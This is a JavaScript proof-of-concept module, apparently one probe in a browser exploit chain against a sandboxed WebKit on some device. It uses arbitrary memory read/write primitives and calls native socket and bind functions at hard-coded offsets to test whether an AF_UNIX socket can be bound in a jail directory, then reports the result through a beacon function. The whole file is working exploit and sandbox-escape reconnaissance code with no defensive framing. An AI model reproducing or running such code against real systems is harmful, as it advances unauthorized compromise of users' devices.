// probe259 — AF_UNIX bind gate on /user/system/webkit (WebKit data tree).
// Every other jail directory returned EACCES; the browser must have a writable
// data dir somewhere, and /user/system/webkit is the remaining candidate.
const P259_PATH = '/user/system/webkit/p259_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P259_fd = -1, P259_bind = -2;

function P259_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P259_sa(path) {
  const p = malloc(2 + path.length + 1);
  write8(p, 2 + path.length + 1);
  write8(p + 1, 1);
  for (let i = 0; i < path.length; i++) write8(p + 2 + i, path.charCodeAt(i) & 0xff);
  write8(p + 2 + path.length, 0);
  return { p, len: 2 + path.length + 1 };
}
function poc_prepare() {
  globalThis.P259_SA = P259_sa(P259_PATH);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { address: S(0x1bb10), args: [1, 1, 0], tag: 'srv' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P259_prev(1);
  P259_fd = fdN === null ? -1 : Number(fdN);
  const sa = globalThis.P259_SA;
  return [
    { address: S(0x1d210), args: [P259_fd, sa.p, sa.len], tag: 'bind' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const v = globalThis.POC_PREV;
  if (v && v[1] !== null && v[1] !== undefined) P259_bind = Number(BigInt.asIntN(64, v[1]));
  beacon('P259', `path=${P259_PATH}|fd=${P259_fd}|bind=${P259_bind}`);
}
